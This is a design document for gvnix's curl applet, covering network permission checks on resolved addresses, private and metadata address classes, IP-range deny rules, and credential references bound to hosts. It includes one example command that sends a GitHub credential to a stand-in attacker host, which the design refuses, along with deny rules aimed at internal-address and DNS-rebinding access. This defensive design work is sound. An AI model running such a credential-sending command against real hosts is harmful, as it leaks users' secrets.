# 13. curl (urlx-based) — network access, permissions, secrets

Owner, 2026-12-05. gvnix gets **one** HTTP client applet, `curl`, built from
[urlx](https://github.com/jonwiggins/urlx) (MIT; "curl, rewritten in Rust": same flags,
output and exit codes; 1,300 of curl's own tests pass). **No `wget`** (owner: curl on the urlx
code is enough). Schedule: the core pieces now (before release 0.1, so the API keeps the
provision); the applet is the first milestone after the release (§8).

## 1. Decisions (owner, 2026-12-05)

| # | Question | Decision |
|---|---|---|
| 1 | Protocols first | HTTP(S) + `file://` (HTTP/1.1, HTTP/2, TLS, compression, HTTP and SOCKS proxies). Other protocols later, one at a time, through the same connect function. Every curl option that applies to the enabled protocols works; an option only for a protocol not enabled is an error naming it ("protocol not enabled in this build"), never silently ignored. |
| 2 | Schedule | Core now (vendor pin, connect function with `net.connect`, `@cred` resolution); the applet after release 0.1. |
| 3 | TLS roots | The system store (`/etc/ssl/certs`, `SSL_CERT_FILE`/`SSL_CERT_DIR`, as curl); the built-in Mozilla roots (webpki-roots) only when the host has none. `--cacert`/`--capath`/`--insecure` as curl. |
| 4 | Literal secrets | Refused unless asked for: `--allow-inline-secrets` per command, or `secrets: { allow_inline: true }` in the user's `config.yml` (for people trying things out, or who keep curl's way). Even then the value is redacted from gvnix's logs, history, audit and `-v`/`--trace`. |
| 5 | Permissions | Provision now, rules later: every connection is `net.connect` on the resolved address with its class (§4); the default policy allows any address and logs. When restrictions are configured, the first releases have **deny rules on IP ranges only** (CIDRs and the classes of §4), checked on each resolved address — so a private DNS resolver that answers with an internal address (crude DNS spoofing) is stopped by the range, whatever the name was. Rules by DNS name (allow lists of hosts) are far-future (owner 2026-12-05, §7). |

## 2. Code layout

- **`vendor/urlx`** — urlx **v0.3.1** (tag commit `7df8bb38`, 2026-08-10) unmodified, pinned
  and checksummed like `vendor/uutils-coreutils` (`vendor/UPSTREAM.md`, `cargo xtask
  vendor-check`). Read-only: the reference, the source of the upstream tests, the base for
  merging a later urlx release (diff old pin → new pin, apply to our copy).
- **`crates/gvnix-urlx`** — our adapted copy of `liburlx` (HTTP(S) + file features only at
  first). Changes from upstream are kept small and listed in its `GVNIX-CHANGES.md`:
  every socket and every name lookup goes through `gvnix-sys`'s connector (§3); files
  (`file://`, cookie jar, HSTS, netrc, `-o`, `-T`, `--cacert`) through the core's file access;
  secrets through §5. No `liburlx-ffi` (the C ABI) at all.
- **`applets/curl`** — urlx's CLI (`urlx-cli`) adapted to the applet contract: stdout, `-o`,
  `-T`, `-D`, `-c`, `-K` go through the stage and `RunCtx::fs()`; the async runtime is a
  current-thread tokio runtime inside `run`; cancel stops transfers. Card
  `docs/applets/curl.md`, goldens against curl 8.5 (Ubuntu 24.04's, in the reference image),
  a local test server in the gates (no internet in CI).

## 3. One connect function

In the HTTP(S) path urlx opens sockets or resolves names in **15 places** (`easy.rs` 5,
`dns.rs` 4, `proxy/socks.rs` 5, `pool.rs` 1); the other protocols add 1–4 each (FTP 4,
WebSocket 2, IMAP 2, …). Each becomes a call to

```rust
// gvnix-sys (mechanism) + gvnix-applet-api (policy)
RunCtx::net_connect(&self, req: &ConnectReq) -> io::Result<Connected>
//   ConnectReq { scheme: "https", host: "api.example.com", port: 443, via: Via::Direct | Via::Proxy{..} }
//   1. resolve `host` (the system resolver; later a policy-chosen one)
//   2. for each address in order (happy eyeballs): classify (§4), authorize
//      `net.connect` on Resource::Net { host, addr, port, class, scheme }, connect
//   3. the first allowed address that answers wins; none allowed -> PermissionDenied
//      naming host, address and class (exit code: curl's 7, "couldn't connect")
```

- The check is on the **resolved address, at connect time** — never on the name alone — so a
  name that resolves to a private address (DNS rebinding) meets the private rule.
- Redirects (`-L`), the proxy hop (the proxy's own address is checked; the target is checked
  as `via: Proxy` so policy can say "public only through the proxy"), alternate addresses
  and retries all call it again.
- A literal IP in the URL is classified the same way. `--resolve`/`--connect-to` change what
  is connected, so they are checked as such.
- Every connection is logged (audit) with host, address, class, port, scheme — allowed or
  not — so the rules can be written from what actually happens.
- A new protocol later = pointing its few connect lines at this function: no new
  permission code.

## 4. Address classes

| Class | IPv4 | IPv6 |
|---|---|---|
| `loopback` | 127.0.0.0/8 | ::1 |
| `private` | 10/8, 172.16/12, 192.168/16 | fc00::/7 (ULA) |
| `link-local` | 169.254/16 (incl. cloud metadata 169.254.169.254) | fe80::/10 |
| `cgnat` | 100.64/10 | — |
| `multicast` | 224/4 | ff00::/8 |
| `unspecified` / `reserved` | 0/8, 240/4, 255.255.255.255 | ::, documentation and other reserved ranges |
| `public` | everything else | everything else |

IPv4-mapped IPv6 (`::ffff:a.b.c.d`) is classified as its IPv4 address. Policy rules (later)
name classes, CIDRs, hosts, ports and schemes, per user/profile (§7); the class table is in
`gvnix-sys` with unit tests per range.

## 5. Secrets in curl

curl takes credentials from arguments (`-u`, `-H`, `--oauth2-bearer`, `-E` key password,
`--proxy-user`, URL userinfo), files (`~/.netrc`, `-K` config) and the environment (proxy
URLs). gvnix keeps them in its secret chain (env `GVNIX_CRED_*` → `$GVNIX_HOME/creds/*.yml`
0600, TPM-encrypted `enc:v1:` values; docs/02 §10), and the command line carries only a
**reference**:

```bash
curl -u @cred:github https://api.github.com/user               # fields user + password
curl --oauth2-bearer @cred:api https://svc.example/v1          # field token
curl -H 'Authorization: Bearer {@cred:api.token}' https://…    # a field inside any header
curl --proxy-user @cred:corp-proxy -x http://proxy:3128 https://…
```

- The reference is resolved by the core **at the last moment** — after `secret.read` is
  authorized — straight into the request: never into argv, environment, history,
  `-v`/`--trace` output (shown as `***`), errors, audit, or a child process.
- **Host binding:** a credential may list `hosts: [api.github.com, "*.corp.example"]`. The core
  then refuses to send it anywhere else (`curl -u @cred:github https://evil.example` fails
  before connecting), and a redirect to another host drops it (curl's behaviour without
  `--location-trusted`; with it, the binding still applies).
- `~/.netrc` (`-n`, `--netrc-file`): read through the core's file access, refused unless
  0600 and the user's.
- **Literal secrets** (decision 4): `-u user:pass`, a password in the URL, a literal value in
  `Authorization`/`Proxy-Authorization`/`Cookie` headers, `--oauth2-bearer TOKEN`: refused
  with a message pointing to `@cred:NAME`, unless `--allow-inline-secrets` or
  `secrets.allow_inline: true`. The canary test (a known value must never appear in any
  output, log or audit) covers both paths.

## 6. What the applet keeps from curl

Flags, output, `-w` variables, exit codes and messages are curl's (urlx's). Differences go
to the card's known differences: protocols not enabled (decision 1), the refusals of §5,
and `net.connect` denials (exit 7 with gvnix's reason on stderr).

## 7. Policy (later; the provision now)

Owner, 2026-12-05:

1. **Default: any address is allowed** (and every connection is audited, §3).
2. **First releases with restrictions: deny rules on IP ranges**, nothing else. A rule names
   CIDRs (`10.0.0.0/8`, `fd00::/8`, `169.254.169.254/32`) or the classes of §4 (`private`,
   `link-local`, …), optionally per scheme/port and per user/profile. `net.connect` is checked
   on **each resolved address**, so the decision never depends on the name: a resolver that
   maps a public-looking name to an internal address (DNS spoofing via a private resolver,
   rebinding) meets the range's deny rule. Deny rules are checked first; an address no rule
   denies is allowed.
3. **Far future: rules by DNS name** (e.g. "only these hosts"). Not planned; names are
   whatever the resolver says, so they are weaker than ranges and would come, if ever, on top
   of the range rules, never instead of them.

`gvnix explain` shows, for a pipeline with `curl`, the addresses it would try and which rule
would deny each. The test hook `GVNIX_TEST_POLICY=deny-net:CLASS[,…]` (api-0.118) is the first
such deny rule, by class.

## 8. Plan

Step 1 done 2026-12-05: `vendor/urlx` pinned; api-0.118 (`RunCtx::net_connect`,
`net_resolve`, `net_target` + `net_authorize`, `AddrClass` in `gvnix-core`, `net.connect`
audited, `GVNIX_TEST_RESOLVE`, `GVNIX_TEST_POLICY=deny-net:…`); api-0.119 (`RunCtx::cred`,
`expand_creds`, `allow_inline_secrets`, `hosts` binding, `secrets.allow_inline`). The
connect function takes plain arguments rather than the `ConnectReq` sketched in §3; the
address classes live in `gvnix-core` (shared by policy, audit and explain), not `gvnix-sys`.

1. **Now (Claude, before the freeze):** vendor pin `vendor/urlx` v0.3.1; `gvnix-sys` address
   classes + connector (resolve, classify, connect; tests per range, rebinding test with a
   fake resolver); `Resource::Net` and `RunCtx::net_connect` with the `net.connect` action
   (allow-all default, audited); `@cred:NAME[.field]` / `{@cred:…}` resolution for applet
   arguments with host binding, and `secrets.allow_inline`. API bump.
1a. **Minimal `curl` in 0.1, a preview (owner 2026-12-07; Claude, core):** HTTP/1.1 and
   HTTPS only, built on the S3 port's client (moved to `crates/gvnix-http`: TLS with rustls and
   the system roots or `--cacert`, Content-Length/chunked/to-close bodies), not urlx. Every
   connection is the applet's `net_connect`; credentials by `@cred` with host binding (§5).
   Options: `-X`, `-H`, `-d`/`--data`/`--data-binary` (`@file`, `@-`), `--json`, `-G`,
   `-o`/`-O`, `-I`, `-i`, `-f`, `-s`, `-S`, `-L` with `--max-redirs`, `-k`, `--cacert`,
   `-w` (`http_code`, `size_download`, `time_total`, `url_effective`, `content_type`,
   `num_redirects`, `\n`), `-m`, `--connect-timeout`, `--retry`/`--retry-delay`/
   `--retry-max-time`, `-A`, `-e`, `-u @cred:NAME`, `--oauth2-bearer @cred:NAME`, `-v` (to
   stderr, secrets as `***`). curl's exit codes and `curl: (N) …` messages for the cases it
   has (3, 6, 7, 22, 23, 26, 28, 35, 47, 60). Rows `gvnix.curl@1` per transfer (`url`, `code`,
   `ok`, `ms`, `size`, `content_type`, `redirects`, `error`) when the output is structured; the
   body goes to stdout as curl does. Not in 0.1: other protocols, HTTP/2, proxies, cookies,
   `-F`, `-C`, `-K`, `.netrc`. Tests against a local test server, and behaviour checked
   against curl 8.5 on the host.
   *Done 2026-12-07* (applets/curl, its NOTES list what was compared). The per-transfer
   rows are not in 0.1: the output is the body as bytes, which `from jsonl`/`from csv` read
   (`from X | to Y` converts without `--schema` since the same day). Rows come with step 2.
2. **After release 0.1 (first milestone):** compatibility without literal secrets (owner
   2026-12-07, option C): curl's `--variable %NAME` with `--expand-header`/`--expand-url`/
   `--expand-data` (curl 8.3+, values from the environment, never in argv) and `.netrc`
   (`-n`, `--netrc-file`, 0600 and the user's), accepted without `--allow-inline-secrets`.
   In 0.1 (option A) a literal secret is refused with a message naming the flag and the
   `config.yml` line, and USAGE has a migration note. Then: `crates/gvnix-urlx` (adapted liburlx, HTTP(S) +
   file), the `curl` applet (card, goldens against curl 8.5, local test server, the urlx/curl
   test cases that apply), then more protocols on request.
